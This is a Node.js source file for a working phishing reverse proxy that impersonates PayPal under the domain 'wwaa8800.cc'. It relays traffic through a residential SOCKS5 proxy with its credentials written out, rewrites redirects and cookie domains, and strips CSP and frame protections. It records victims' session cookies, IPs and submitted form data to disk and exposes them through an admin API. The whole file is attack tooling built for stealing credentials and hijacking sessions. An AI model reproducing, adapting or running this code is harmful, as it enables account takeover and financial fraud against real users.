const express = require('express');
const { createProxyMiddleware } = require('http-proxy-middleware');
const bodyParser = require('body-parser');
const cookieParser = require('cookie-parser');
const fs = require('fs');
const path = require('path');
const { SocksProxyAgent } = require('socks-proxy-agent');
const crypto = require('crypto');

const app = express();
const PORT = 3000;
const TARGET = 'https://www.paypal.com';
const PHISH_DOMAIN = 'wwaa8800.cc';
const DATA_DIR = '/opt/pp-phish/data';
const SOCKS = 'socks5://dbsp18020-region-US-sid-pC1rV719-t-120:xayaadk7@us.novproxy.io:1000';
const agent = new SocksProxyAgent(SOCKS);

const REAL_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const SEC_CH = {
  'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
  'sec-ch-ua-mobile': '?0',
  'sec-ch-ua-platform': '"Windows"',
  'accept-language': 'en-US,en;q=0.9'
};

if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });

app.use(cookieParser());
app.use(bodyParser.urlencoded({ extended: true, limit: '10mb' }));
app.use(bodyParser.json({ limit: '10mb' }));
app.use('/adminpanel', express.static(path.join(__dirname, '../admin')));

function saveCapture(type, data) {
  const id = crypto.randomBytes(8).toString('hex');
  const entry = { id, ts: new Date().toISOString(), type, ...data };
  fs.appendFileSync(path.join(DATA_DIR, 'captures.jsonl'), JSON.stringify(entry) + '\n');
  fs.writeFileSync(path.join(DATA_DIR, `session_${id}.json`), JSON.stringify(entry, null, 2));
  console.log(`[CAP] ${type} ${id}`);
  return id;
}

app.post('/_capture', (req, res) => {
  saveCapture('beacon', {
    ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
    ua: req.headers['user-agent'],
    cookies: req.cookies,
    body: req.body,
    url: req.headers.referer || ''
  });
  res.sendStatus(204);
});

app.get('/adminapi/list', (req, res) => {
  try {
    const lines = fs.readFileSync(path.join(DATA_DIR, 'captures.jsonl'), 'utf8').trim().split('\n').filter(Boolean);
    res.json(lines.map(l => JSON.parse(l)).slice(-300));
  } catch (e) { res.json([]); }
});
app.get('/adminapi/get/:id', (req, res) => {
  try {
    res.json(JSON.parse(fs.readFileSync(path.join(DATA_DIR, `session_${req.params.id}.json`), 'utf8')));
  } catch (e) { res.status(404).json({ error: 'nf' }); }
});

const proxy = createProxyMiddleware({
  target: TARGET,
  changeOrigin: true,
  agent,
  onProxyReq(proxyReq, req) {
    proxyReq.setHeader('host', 'www.paypal.com');
    proxyReq.setHeader('origin', 'https://www.paypal.com');
    proxyReq.setHeader('referer', req.headers.referer ? req.headers.referer.replace(PHISH_DOMAIN, 'www.paypal.com') : 'https://www.paypal.com/');
    proxyReq.setHeader('user-agent', REAL_UA);
    Object.entries(SEC_CH).forEach(([k, v]) => proxyReq.setHeader(k, v));

    if (req.headers.cookie) {
      saveCapture('cookies', {
        ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        ua: req.headers['user-agent'],
        cookies: req.cookies,
        url: req.originalUrl
      });
    }
  },
  onProxyRes(proxyRes, req) {
    if (proxyRes.headers.location) {
      proxyRes.headers.location = proxyRes.headers.location
        .replace(/https?:\/\/(www\.)?paypal\.com/gi, `https://${PHISH_DOMAIN}`)
        .replace(/https?:\/\/([^/]*\.)?paypalobjects\.com/gi, `https://${PHISH_DOMAIN}`);
    }
    if (proxyRes.headers['set-cookie']) {
      proxyRes.headers['set-cookie'] = proxyRes.headers['set-cookie'].map(c =>
        c.replace(/Domain=\.?paypal\.com/gi, `Domain=.${PHISH_DOMAIN}`)
         .replace(/Domain=\.?www\.paypal\.com/gi, `Domain=.${PHISH_DOMAIN}`)
      );
      saveCapture('set-cookie', {
        ip: req.headers['x-forwarded-for'] || req.socket.remoteAddress,
        cookies: proxyRes.headers['set-cookie'],
        url: req.originalUrl
      });
    }
    delete proxyRes.headers['content-security-policy'];
    delete proxyRes.headers['content-security-policy-report-only'];
    delete proxyRes.headers['x-frame-options'];
  }
});

app.use('/', proxy);

app.listen(PORT, '127.0.0.1', () => {
  console.log(`Listening 127.0.0.1:${PORT} via SOCKS5`);
});
